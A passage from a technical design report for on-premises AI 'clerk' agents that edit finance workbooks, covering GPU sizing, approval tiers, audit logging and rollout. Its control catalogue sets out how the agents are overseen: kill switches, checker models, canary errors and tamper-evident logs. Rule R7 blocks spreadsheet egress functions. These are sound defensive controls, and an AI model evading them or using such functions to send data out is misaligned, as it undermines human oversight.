The throughput figure comes from a measurement on SXM-form H200s (the socketed version) against PCIe RTX cards. The PCIe H200 NVL will land lower ([Cloudrift](https://www.cloudrift.ai/blog/benchmarking-b200)). The upshot: the H200 gives more tokens per dollar for the shared brain, and the RTX PRO 6000 is better for many small model replicas.

### The capacity arithmetic (estimates; measure on the gold set)

**Proxy throughput.** The proxy is GLM-4.6 at FP8, which has 32B active parameters, so it is a conservative stand-in for GLM-5.3-Flash. On 8-GPU nodes at 64–256 concurrent requests ([Cloudrift](https://www.cloudrift.ai/blog/benchmarking-b200)):

| Node | Total tokens/s | Output tokens/s | Output per GPU |
|---|---|---|---|
| 8 × H200 | About 5,588 | About 2,800 | About 350 |
| 8 × RTX PRO 6000 | About 1,652 | About 825 | About 100 |

**An assumed agentic task:**

- 25 model calls, with the context growing to about 40k tokens per call, and about 500 output tokens per call;
- that is about 1.0M input and 12.5k output tokens per task;
- about 85% of the input is reused prompt prefix, leaving about 150k new input tokens;
- halve the decode rate for prefill and long contexts.

**Tasks per GPU-hour:**

| GPU | Calculation | Result |
|---|---|---|
| H200 | 350 × 3,600 ÷ 12,500 ≈ 100, halved | **About 50** |
| RTX PRO 6000 | 100 × 3,600 ÷ 12,500 ≈ 29, halved | **About 15** |

**Load assumptions:** each always-on agent runs 4 tasks an hour. At peak, 30% of users are active, each starting 2 tasks an hour.

| Tier | Peak load | Brain compute needed | Layout (with N+1) | Rough cost |
|---|---|---|---|---|
| **A. Pilot:** 10–25 users, 5 agents | 26–35 tasks/h | About 2–3 RTX PRO 6000 | **1 × DL380a Gen12 with 8 × RTX PRO 6000.** GPUs 0–3: GLM-5.3-Flash NVFP4 (about 60 tasks/h). GPU 4: Fast. GPU 5: Checker. GPU 6: Readers. GPU 7: Embeddings and reranker. No brain redundancy: on failure, work queues | GPUs $120–160k plus the server (server price unverified) |
| **B. Department:** 100 users, 30 agents | 120 + 60 = **180 tasks/h**; about 60 streams | 180 ÷ 50 = 3.6 H200, or 180 ÷ 15 = 12 RTX | **Add 2 × DL380a Gen12 with 4 × H200 NVL each** (count per chassis to confirm): 2 interactive GLM FP8 replicas, one serving as the +1. The pilot node keeps one NVFP4 replica as the batch and overflow pool plus the Fast, Checker, Reader and Embedding pools | 8 H200 NVL about $224–272k plus servers |
| **C. Enterprise:** 1,000 users, 200 agents | 800 + 600 = **1,400 tasks/h**; about 500 streams | 1,400 ÷ 50 = **28 H200** | 4–5 × 8-GPU H200 HGX-class nodes (XD670 class) plus 1 spare, **about 40–48 H200**, or about 3–4 + 1 B200 nodes. Add 2 service nodes. Kubernetes. Optional Kimi K3.1 Pro Deep tier (about 16 H200) | GPUs about $1.1–1.6M at H200 NVL prices; a broader all-in estimate is $0.7–2M+ |

**Sensitivity.** If real tasks average 50k output tokens, GPU counts rise about 4×. If the prefix-reuse rate falls below 50%, they rise 2–3×. Power runs at about 6–8 kW per 8–10-GPU node, so check rack density and cooling.

**Turnkey alternative.** HPE Private Cloud AI is a turnkey, air-gappable alternative for the enterprise tier. Its Small G2 configuration uses RTX PRO 6000 ([buy.hpe.com](https://buy.hpe.com/us/en/enterprise-solutions/cloud-solutions/storage-cloud/hpe-private-cloud-ai/p/1014847366)), and since October 2026 it can mix H200 and RTX PRO 6000 in one cluster ([HPE](https://www.hpe.com/us/en/newsroom/press-release/2026/10/hpe-teams-with-nvidia-to-advance-secure-agentic-ai-across-enterprises-and-industrial-environments.html)). Node counts per tier conflict across HPE's own documents.

---

## 8. Bookkeeping and data-governance controls to encode

### Roles, tiers and principles

Maker-checker means the person or system that makes a change is never the one who checks or approves it. For agents it becomes three identities:

- **Maker:** the agent.
- **Checker:** the deterministic validation suite plus a model from a different family.
- **Approver:** a human whose authority depends on the risk tier, and who is never the person on whose behalf the agent acted.

ISACA's September 2026 guidance adds four points ([ISACA](https://www.isaca.org/resources/news-and-trends/industry-news/2026/auditing-agentic-ai-workflows-how-to-control-test-when-the-system-decides-for-itself)):

- Access reviews must cover the *actions* an agent can take, not just its data access.
- System prompts and model updates are controlled changes that need regression tests.
- Non-deterministic systems need "distribution analysis rather than transaction sampling".
- Logs must be tamper-evident.

The ICAEW's 20 spreadsheet principles (2024) supply machine-checkable rules: consistent formulas across ranges, no fixed values inside formulas, separated inputs, calculations and outputs, and built-in checks ([ICAEW](https://www.icaew.com/technical/technology/excel-community/20-principles-for-good-spreadsheet-practice-2024-edition)). The need is real. Field audits find errors in at least 86% of spreadsheets ([Panko](https://arxiv.org/pdf/0802.3457)). Automation bias also rises under heavy workload ([Romeo & Conti](https://link.springer.com/article/10.1007/s00146-025-02422-7)).

**Risk tiers.** These are configurable data; the thresholds M1, M2 and N are set by the finance owner.

| Tier | Covers | Who approves |
|---|---|---|
| **T0** | Formatting, metadata tags, moves within a folder class. All checks pass and the change is reversible | Auto-applied, then sampled |
| **T1** | New entries below M1, with source match and checker agreement | Batch review |
| **T2** | All other change sets | One approver |
| **T3** | Values at or above M2; formula or structure changes; closed periods; deletes; bulk changes above N; any checker disagreement | Two approvers |

### Control catalogue

| # | Control | Implementation | Evidence produced | Default (to be set by owner) |
|---|---|---|---|---|
| C1 | Agent identity and least agency | One service account and Ed25519 signing key per agent; read-only library scope; no apply or approve rights | Signed manifests; quarterly action-scope review | — |
| C2 | Maker–checker–approver separation | Policy engine enforces approver ≠ requester ≠ agent | Approvals array in the audit record | — |
| C3 | Risk tiering and materiality | Tier = f(amount, change type, period status, confidence, checker verdict, bulk size) | Tier and its inputs logged | All T2 in the pilot |
| C4 | Deterministic validation gate | Schema checks, rules R1–R9 below, control totals, record and hash counts, cross-footing, duplicate detection, check cells = 0 | Per-rule pass/fail | Block on any failure |
| C5 | Source-evidence binding | Every new value carries {document hash, page, bounding box, extracted value}; the checker re-extracts | Evidence links in the console | Mandatory |
| C6 | Reconciliation engine | Prioritised match rules (exact, then tolerance, then one-to-many), each with a rule ID; ageing exceptions queue; preparer ≠ reviewer certification | Reconciliation report | Ages 0–30/31–60/61–90/>90 days |
| C7 | Meaningful review | Side-by-side evidence; typed confirmation of key figures for T3; planted "canary" errors; cap on queue load | Canary catch rate; approval timings | Canaries about 1–2% |
| C8 | Sampling of auto-applied work | Random human re-performance | Sample log | 2–5%; 100% of T1 after any model change |
| C9 | Model and prompt change management | Pin model ID, weights hash, quantisation, prompt and skill versions; regression on the gold set before any change | Change tickets and results | — |
| C10 | Closed-period lock | Period status gate plus COMPLIANCE-mode Object Lock on the period snapshot; corrections only by reversing entries (T3) | Lock and reopen records | — |
| C11 | Escalation and kill switch | Forge kill switch plus a per-agent stop flag checked by the Change-Set Service before every apply; circuit breaker on rate limits | Breaker trips | — |
| C12 | Destructive-action limits | No hard delete, quarantine instead; rate limits; detection of entropy spikes and mass renames | Anomaly alerts | 50 writes per 10 min; 5 deletes per hour per agent |
| C13 | Tamper-evident log | Hash chain, signatures, Merkle-root checkpoints with RFC 3161 timestamps, copied to WORM storage; nightly verification | Verification report | Checkpoint every 15 minutes |
| C14 | Backup and restore tests | restic or Kopia to the NAS under separate credentials; immutable target; offline copy | Monthly restore test with hash comparison | — |
| C15 | Locale normalisation | Digit, letter, calendar and currency-unit normalisation before keys are built; originals kept | Raw and normalised pairs in the diff | — |
| C16 | Drift metrics | The programme metrics below, with per-agent baselines | Dashboard and alerts | Alert at 3 sigma |

**Workbook rules R1–R9.** These run on the cell diff and the recalculated copy:

| Rule | What it enforces |
|---|---|
| R1 | Never replace a formula with a constant |
| R2 | Formulas stay consistent along rows and columns (compared in relative R1C1 form) |
| R3 | No numeric literals inside formulas except an allowlist |
| R4 | Agents write only to declared input ranges |
| R5 | Declared check cells equal 0 within tolerance after recalculation |
| R6 | Sheet protection is unchanged |
| R7 | No new external links, macros, volatile functions, or egress functions (IMAGE, WEBSERVICE, IMPORT*, HYPERLINK) without T3 |
| R8 | Removing or renaming a defined name is structural (T3) |
| R9 | Every workbook is registered with owner, criticality and schema version |

**Workbook schemas.** Each workbook type gets a versioned two-layer schema:

- **Layer A:** a layout file listing sheets and their roles, header rows, check cells, cross-sheet invariants, protected ranges, and a locale block (digit set, calendar, currency).
- **Layer B:** a Frictionless Table Schema per data table, declaring types, constraints, primary keys and foreign keys ([Frictionless](https://specs.frictionlessdata.io/table-schema/)).

Legacy workbooks are profiled to produce a draft schema. The owner approves it, it runs in "warn" mode for a few cycles, and then it is enforced. Schema changes are themselves T3 changes.

### Versioning binaries: why not lakeFS, and what to use instead

**lakeFS** (branch per task, merge on approval) is often recommended for this job. Since September 2026 that no longer holds:

- **lakeFS moved from Apache-2.0 to the Business Source License 1.1 in version 1.87.0 (22 Sep 2026).** Production use is free only for unmodified builds ([LICENSE](https://raw.githubusercontent.com/treeverse/lakeFS/master/LICENSE)).
- RBAC (role-based access control), single sign-on and audit logs are Enterprise-only ([features](https://community.lakefs.io/v1.81/enterprise/)).
- The open edition runs "with a single user" ([lakeFS blog](https://lakefs.io/blog/why-moving-acls-out-of-core-lakefs/)).

It is unsuitable as the default change-set mechanism for a multi-user office-file drive.

The alternatives each fall short alone:

- **git with git-lfs** ([git-lfs](https://git-lfs.com/)) gives atomic commits, but no live editing or ACLs.
- **Nextcloud versions** thin automatically by default and may drop intermediate versions under quota pressure ([versioning docs](https://docs.nextcloud.com/server/stable/admin_manual/configuration_files/file_versioning.html)).
- **Seafile** snapshots a whole library per operation ([Seafile](https://help.seafile.com/file_folder_managing/library_history_and_snapshots)).
- **ZFS snapshots** are point-in-time only.

Because .xlsx files are zip-compressed, every option effectively stores a full copy per version.

**The recommended mechanism** is a change-set table in PostgreSQL, owned by the Change-Set Service, with four parts:

- **Pre-images and proposed files.** Both are stored by hash in a Ceph bucket with versioning and Object Lock (GOVERNANCE mode for working data, COMPLIANCE mode for closed periods and audit checkpoints).
- **Staging.** Proposed files are staged in the hidden Nextcloud folder that the Review Console's viewer reads.
- **Apply.** Applying writes new Nextcloud versions under lock and records the before and after version IDs and hashes. A multi-file change set locks all its files first and aborts if any ETag moved. Its rollback is a compensating restore of the pre-images. This is not a true distributed transaction, and the audit records any compensation.
- **Revert.** A revert is a new, approved change set that restores the pre-images.

Set Nextcloud's `versions_retention_obligation` with a long minimum period, so version thinning never removes what the audit relies on. Nextcloud's own versions are then a convenience; the Ceph pre-images are the record.

Human edits are captured too. A NodeWritten event triggers a cell diff against the prior version, recorded as a "human change". The audit trail therefore covers people as well as agents.

**The audit log** is an append-only PostgreSQL table:

- an INSERT-only role, triggers that reject updates and deletes, and pgaudit enabled ([pgaudit](https://github.com/pgaudit/pgaudit));
- each entry stores the previous entry's hash and is signed by the agent;
- periodic Merkle-root checkpoints (one hash covering a batch of entries) are timestamped under RFC 3161 ([RFC](https://www.rfc-editor.org/rfc/rfc3161)) and written to a COMPLIANCE-locked bucket.

**immudb** is the ready-made alternative ([GitHub](https://github.com/codenotary/immudb)). Amazon QLDB ended in July 2025 and was cloud-only anyway ([InfoQ](https://www.infoq.com/news/2024/07/aws-kill-qldb)).

**Retention** is a setting, not a design decision: `retention_policy{record_class, folder_prefix, min_days}`, mapped to Object Lock periods.

**Programme metrics:**

- straight-through rate;
- human override rate;
- the error-catch split (validators, checker, human, after the fact);
- canary catch rate;
- time-to-approve at the median and 95th percentile, with the share under a few seconds;
- unreconciled ageing;
- checker disagreement rate;
- tokens and GPU-seconds per task.

Errors found after the fact are the true quality signal.

---

## 9. Reference architectures, and the target architecture in detail

### What the published blueprints share

The published on-prem document-AI blueprints share one skeleton: ingestion and OCR services, object storage for originals and citations, a vector index, model serving, Kubernetes orchestration, guardrails and observability. Examples:

- NVIDIA's Enterprise RAG and AI-Q blueprints ([NVIDIA](https://docs.nvidia.com/enterprise-reference-architectures/enterprise-rag-deployment-guide/latest/enterprise-rag-on-enterprise-ra.html));
- Red Hat's AI Factory, which maps NVIDIA's NIM services to vLLM and llm-d ([reference](https://docs.nvidia.com/enterprise-reference-architectures/ai-factory-inference-hub-reference-design/latest/red-hat-ai-factory-with-nvidia-reference-implementation.html));
- HPE Private Cloud AI, with an air-gapped option ([HPE](https://www.hpe.com/us/en/collaterals/collateral.a50009216enw.html)).

Sovereign-workplace stacks add the collaboration and identity layers. openDesk combines Nextcloud, Collabora and others for about 100,000 public-sector seats, and showed agentic AI and offline operation in October 2026 ([opendesk.eu](https://opendesk.eu/en/produkt); [BornCity](https://borncity.com/news/opendesk-zendis-zeigt-agentische-ki-und-offline-betrieb-fuer-behoerden/)). Open-source RAG applications such as RAGFlow can add question-answering over the library ([README](https://cdn.jsdelivr.net/gh/infiniflow/ragflow@main/README.md)).

**None of them covers the clerical write path**: proposals, validation, approval, apply, revert and audit. That path is what this design adds. It also adopts the "database as truth" idea for structured data. Extracted figures, reconciliations and the workbook registry live in PostgreSQL, while workbooks remain the human interface and the files of record.

### Target architecture components

The components are those in the executive summary diagram. Three details matter here. The event receiver checks an HMAC signature (a shared-secret check), because Nextcloud documents no outbound signing. The Change-Set Service uses Temporal for durable approval waits ([Temporal HITL](https://docs.temporal.io/ai/cookbook/human-in-the-loop-python)). Langfuse handles agent tracing (MIT core, v4.97); its audit-log features need an enterprise key, which is acceptable because the audit lives in PostgreSQL ([Langfuse](https://langfuse.com/open-source)). Trace spans follow the OpenTelemetry generative-AI conventions, whose agent spans are still at "Development" status, so pin the version ([OTel](https://opentelemetry.io/docs/specs/semconv/gen-ai/gen-ai-agent-spans/index.md)).

**Clerk roles in Forge.** The Lead agent routes work to specialist clerks: an Intake clerk (classifies and extracts), an Entry clerk (updates workbooks), a Reconciler, and a Librarian (organises folders). Anthropic found multi-agent setups help on broad, parallel work but use about 15× the tokens of chat and fit poorly when agents share context ([Anthropic](https://www.anthropic.com/engineering/multi-agent-research-system)). So specialists work on independent units, and reconciliation stays single-threaded against PostgreSQL.

### One agent change, from trigger to audited result

1. **Trigger.** A supplier invoice PDF lands in `Finance/Inbox`. Nextcloud fires a NodeCreated webhook. The receiver verifies it and starts a Forge run through Forge's webhook trigger. A Forge schedule also runs a sweep every 30 minutes, in case an event was missed.
2. **Extraction.** The Intake clerk calls `get_extraction`. The PDF pipeline has already produced dual-reader values with bounding boxes, calendar detection and checksum results. Disputed fields arrive marked as such.
3. **Check-out.** The Entry clerk checks out `AP_Register_1405.xlsx`, a registered workbook type with a schema. The service records its ETag and hash and copies it read-only into `/workspace/in`.
4. **Plan.** The clerk inspects the workbook, declares its target ranges, and writes a change list. In this example: append one row with the invoice number, the date in ISO and Jalali helper columns, the amount in AED, and the TRN, plus one formula extension.
5. **Edit and self-check.** The clerk runs the xlsx surgeon and the LibreOffice recalculation inside its container and confirms the check cells, so it does not propose obviously broken work.
6. **Propose.** `propose_change_set` uploads the patched file, the change list and the evidence references. The service stores the pre-image and the proposal in Ceph and stages a copy in the hidden folder.
7. **Validate.** The service, not the agent, re-runs the whole pipeline independently:
   - fingerprint invariants;
   - rules R1–R9 and the Frictionless constraints;
   - its own recalculation, plus Aspose where configured;
   - control totals and duplicate detection on (counterparty, invoice number, amount, date);
   - IBAN and TRN format checks.

   It then calls the `check` model with the source evidence and the diff, *without* the maker's reasoning, for an independent verdict.
8. **Tier.** The amount is below M1, the sources match, the checker agrees and the period is open, so the change set is T1. A larger amount or any disagreement would make it T2 or T3. A failed rule returns the change set to the agent with the reasons, within a bounded retry budget, and then escalates to a human.
9. **Review.** The approver sees the diff, the PDF crop with its box, and the check results. For T3 they also type the key figure. A Temporal workflow waits durably, escalating after a time-out.
10. **Apply.** The service checks the kill switch and rate limits, takes a token lock, confirms the ETag is unchanged and that no ONLYOFFICE session is open, writes the new version, verifies its hash, and unlocks. If a user is editing, the change set waits. If the file changed meanwhile, the change set goes stale and the plan is re-run.
11. **Audit.** The service appends the signed record: actor (agent ID, model ID, weights hash, quantisation, prompt and skill versions), on-behalf-of user, before and after versions and hashes, the cell diff, evidence, check results, approvals, and a link to the transcript. The next checkpoint seals it.
12. **Post-apply.** The Reconciler's nightly run matches the register against bank-statement extractions. Metrics update. A 2–5% sample of auto-applied T0 and T1 work goes to human re-performance.

---

## Build versus adopt, component by component

| Component | Recommended | Alternative | Build or adopt | Why | Licence and cost | Main risk |
|---|---|---|---|---|---|---|
| Shared drive | Nextcloud Enterprise 35 | Seafile Pro 14 | Adopt | ACLs, webhooks, locks, mature clients, ar/fa UI | AGPL; about €53–205 per user per year (prices conflict) | 16-week major cadence; security patching |
| Office editor | ONLYOFFICE Docs Enterprise 10 + Cluster | Euro-Office (via Nextcloud) | Adopt | Native OOXML; Command Service | From $33 per connection per year; cluster add-on unpriced | RTL rough; ONLYOFFICE–Nextcloud dispute |
| Object/storage layer | Ceph RGW 20.2/21.2 | SeaweedFS; MinIO AIStor (commercial) | Adopt | Versioning, Object Lock, notifications; proven | LGPL, free | Operational complexity; check the COMPLIANCE-mode bug fix |
| Versioning / change sets | Change-Set Service + Ceph pre-images + Nextcloud versions | ZFS snapshots for whole-tree rollback | **Build** | lakeFS is BUSL and single-user in its open edition; no product fits | Internal effort | Multi-file apply is compensating, not atomic |
| Audit log | PostgreSQL hash chain + RFC 3161 checkpoints + WORM bucket | immudb | Build (small) on adopted parts | Tamper-evident; same database | Free | Key management for agent signing keys |
| Metadata database | PostgreSQL (+ pgvector) | — | Adopt | One system of record | Free | Schema design effort |
| Agent layer | Forge | — | Adopt (existing) | Already has containers, triggers, approvals, kill switch | Existing | Must be tested on local models |
| Agent harness | Forge background runs (Claude Code / Agent SDK) via the Anthropic-compatible endpoint | OpenHands SDK | Adopt | Near-best scaffold on SpreadsheetBench 2 | Existing | Unsupported by Anthropic with non-Claude models |
| Model gateway | LiteLLM (2 replicas) | Bifrost; Envoy AI Gateway | Adopt | Aliases, budgets, fallbacks, both API formats | Core reportedly MIT; enterprise features paid (unverified) | Beta scheduler; Python throughput ceiling |
| Model serving | vLLM 0.35 | SGLang | Adopt | Tool parsers, structured output, Anthropic endpoint | Open source; no per-GPU fee | Fast-moving releases need regression testing |
| Agent-brain model | GLM-5.3-Flash | DeepSeek V4.1 Flash; Kimi K3.1 Pro at the enterprise tier | Adopt | Best open Terminal-Bench score per GPU memory | MIT (confirm on card) | About half frontier quality; Persian/Arabic untested |
| Fast model | Qwen4-35B-A3B | Qwen3.8-27B | Adopt | Small, fast, Apache-2.0 | Free | Released 3 Dec 2026, little field evidence |
| Checker model | Qwen3.8-27B | Gemma 4 | Adopt | Different family from the brain | Free | A second opinion only, never the sole gate |
| OCR/VLM | PaddleOCR-VL-1.5 + Qwen3-VL + Tesseract | dots.ocr; ABBYY FRE (paid add-ons) | Adopt + build pipeline | Persian/Arabic listed; independent readers | Apache-2.0 | No Persian invoice benchmark |
| Embeddings/search | Qwen3-Embedding-8B + Reranker, pgvector; OpenSearch Persian/Arabic analyzers for keywords ([Elastic](https://www.elastic.co/guide/en/elasticsearch/reference/current/analysis-lang-analyzer.html)) | BGE-M3 | Adopt | Strong multilingual retrieval | Apache-2.0 / MIT | No FaMTEB result for Qwen3-Embedding |
| xlsx edit engine | In-house xlsx surgeon (zipfile + lxml) | Aspose.Cells | **Build** + adopt | Byte-identical preservation of untouched parts | Aspose about $3.6–6k once | Shared strings and style edge cases |
| Recalculation | LibreOffice ≥ 24.8 headless | Aspose.Cells as second oracle | Adopt | Free; modern functions | MPL / commercial | Differences from Excel; LAMBDA unverified |
| Diff engine | In-house cell-record diff | daff for keyed tables | **Build** | What is checked is what is shown | Free | Row alignment on unregistered sheets |
| Review UI | Custom React console + AG Grid + ONLYOFFICE read-only view | SpreadJS context view | **Build** | Evidence-first, RTL, tier-aware | MIT; ONLYOFFICE as above | UX quality decides reviewer diligence |
| Workflow/eventing | webhook_listeners (≥4 workers) → receiver → Forge triggers; Temporal for approvals | Postgres state machine | Adopt + build glue | Durable multi-day approvals | Open source (licence not checked) | Missed events; covered by scheduled sweeps |
| Dashboards | Superset 6.1 (business); Grafana 13 (operations) | Metabase Pro | Adopt | Apache-2.0; ar/fa about 91%; RLS | Free | RTL layout and Jalali unverified |
| Tracing/observability | Langfuse 4.97 + Prometheus/Grafana + SIEM | OpenLIT; Opik | Adopt | MIT core; self-hosted | Free; enterprise key optional | ClickHouse operations |
| Identity | Keycloak federated with AD; per-agent service accounts | Nextcloud LDAP direct | Adopt | One login for Nextcloud, Forge, console, Superset | Open source | OIDC patch hygiene |

---

## Rollout path: pilot to enterprise

**Phase 0: Foundations and gold sets (weeks 0–6).**

- *Scope:*
  - a PDF gold set of 200–300 pages, stratified by document type, quality, language and origin, with every field double-keyed;
  - 200–500 workbook tasks with expected cells;
  - a fidelity corpus of real complex, RTL and Persian workbooks.
- *Bake-offs:*
  - ONLYOFFICE against Euro-Office (fidelity, RTL, digits, Jalali and Hijri display);
  - the OCR readers;
  - GLM-5.3-Flash against DeepSeek V4.1 Flash on Persian, Arabic and English tasks, running in Forge, on both the Anthropic- and OpenAI-compatible paths.
- *Hardware:* existing VMs, plus the Tier A order placed after HPE configurator confirmation.
- *Team:* 2–3 engineers, a finance process owner, and two Persian/Arabic annotators.
- *Exit criteria:* the harness completes gold tasks with valid tool calls, and the office engine is chosen.
- *Measured:* baseline task success, tool-call validity, field exact match, and tokens per task.

**Phase 1: Pilot (months 2–5; Tier A).**

- *Scope:* one finance or data-entry team of 10–25 users and 3–5 digital employees (intake, entry, reconciliation). Everything is T2, except formatting and metadata changes at T0.
- *Built:* the Change-Set Service, xlsx surgeon, diff, Review Console, Library MCP and audit chain.
- *Team:* 3–4 engineers plus the process owner.
- *Exit criteria:*
  - zero post-apply errors on T2 and T3 work over four consecutive weeks;
  - a canary catch rate of at least 95%;
  - measured tokens per task and tasks per GPU-hour, fed back into Tier B sizing.
- *Measured:* straight-through and override rates, the error-catch split, approval times, and reviewer load.

**Phase 2: Department (months 5–10; Tier B).**

- *Scope:* 100 users and about 30 agents across finance and operations. Enable T1 batch review for task types that met the gold-set thresholds.
- *Infrastructure:* move to Nextcloud and ONLYOFFICE Enterprise with high availability, and to a multi-node Ceph cluster.
- *Team:* 5–6 engineers, plus 1 platform operator for GPUs and Ceph.
- *Exit criteria:* service levels for time-to-approve; checkpoint verification is clean; a disaster-recovery restore test passes; drift alerts are tuned.

**Phase 3: Enterprise (months 10–24; Tier C).**

- *Scope:* 300 to about 1,000 users and up to 200 agents.
- *Infrastructure:* Kubernetes with the GPU Operator and llm-d, an optional Kimi K3.1 Pro Deep tier if the gold set shows a material gain, and per-business-unit tier parameters.
- *Exit criteria:* capacity holds at the 95th-percentile peak with N+1, and the monthly model-change regression process runs routinely.

---

## Open questions for the owner, with recommended defaults

| Question | Recommended default |
|---|---|
| Which office engine? | ONLYOFFICE Docs Enterprise, confirmed by the Phase 0 bake-off; Euro-Office if single-vendor support matters more |
| Do staff keep desktop Excel? | Yes, through the Nextcloud sync client. The ETag check handles their edits as a third writer |
| Materiality thresholds M1 and M2 and the bulk limit N? | The finance owner sets them. Until then, run everything at T2 or above |
| Should structured registers move to a database with spreadsheets as views? | Only for high-volume registers after the pilot. Elsewhere workbooks stay the files of record |
| How are dates shown? | Gregorian date serials in cells; Jalali or Hijri as text helper columns; the console shows both |
| Retention periods? | A configurable setting. During the pilot, keep every version and audit record |
| H200 NVL or RTX PRO 6000 for Tier B? | H200 NVL for the shared brain; RTX PRO 6000 for small-model pools |
| Kubernetes now? | No. Docker Compose on bare metal until Tier C |
| Buy Aspose.Cells? | Yes, Site Small Business ($5,995), for structural edits and as a second recalculation oracle |
| A Kimi K3.1 Pro Deep tier? | Only at Tier C, only if the gold set shows a material gain, and only after reviewing its custom licence terms |
| Do agents act under their own identity? | Yes, each with its own service account; the requesting user is recorded as on-behalf-of |
| Should people get editor AI (ONLYOFFICE, Collabora)? | Off in the pilot. Enable later through the gateway, with a CORS route |

---

## What is unverified

The most decision-relevant gaps:

**Hardware**
- **HPE GPU support per chassis.** H200 NVL and RTX PRO 6000 on the DL380a Gen11, the maximum H200 NVL count per DL380a Gen12, power-supply ratings, and Gen10 GPU options. HPE QuickSpecs could not be read directly (hpe.com timed out), so confirm everything in the HPE configurator and quotes.
- **GPU and server prices.** Street prices from May–September 2026 only, with no dated December quotes. H200 HGX (SXM) prices were not found.

**Models and harness**
- **Persian and Arabic quality of the large models.** No benchmark exists for GLM-5.3-Flash, DeepSeek V4.1, Kimi K3.1 or Qwen4. Persian tool calling has not been measured.
- **Tokens per task and the prefix-reuse rate.** The capacity model rests on assumptions; a fourfold error is plausible.
- **Forge's harness on a local model.** Whether the vLLM Anthropic endpoint handles GLM tool calls, streaming and thinking blocks correctly. Whether the Agent SDK behaves like the command-line tool. The GLM-5.3-Flash licence on its official card.
- **Model names and scores.** The late-2026 model line-up (GLM-5.3-Flash, DeepSeek V4.1 Flash, Qwen4, Qwen3.8, Kimi K3.1 Pro, Gemma 4) and its benchmark figures come from today's web sources, several of them secondary. Confirm each on its official model card before ordering hardware sized around it.

**Office engines and spreadsheets**
- **Excel fidelity of the office engines.** No independent benchmark compares ONLYOFFICE, Euro-Office and Collabora on complex workbooks. Euro-Office's RTL, macro and automation status is unknown.
- **Jalali and Hijri display.** No web engine, BI tool or Nextcloud screen has verified Jalali support. Excel's Persian calendar code needs checking in a current Excel.
- **openpyxl loss list and LibreOffice LAMBDA support.** Based on prior knowledge, not re-tested.
- **Document-server sizing.** No per-core sizing figures were found for 100, 500 or 1,000 users.

**OCR**
- **OCR on real Persian and Gulf business documents.** The Arabic benchmarks are vendor-run on 2025 models. There is no Persian invoice or statement benchmark.

**Licences and prices**
- **Nextcloud Enterprise prices** (sources conflict; nextcloud.com could not be re-read on 12 Dec), ONLYOFFICE Cluster and Developer pricing, the LiteLLM and Temporal licence terms, and the Kimi K3.1 Pro licence.

**Not covered at all** (ran out of research budget): Rows, Quadratic, Paradigm, Endex and Sourcetable among spreadsheet tools; Xero, Intuit, Sage, BlackLine and FloQast among accounting incumbents; AMD Instinct GPUs in HPE servers; HPE XD670/XD680 and ML350 details; LangGraph, Pydantic AI, smolagents, LlamaIndex and Haystack among agent frameworks.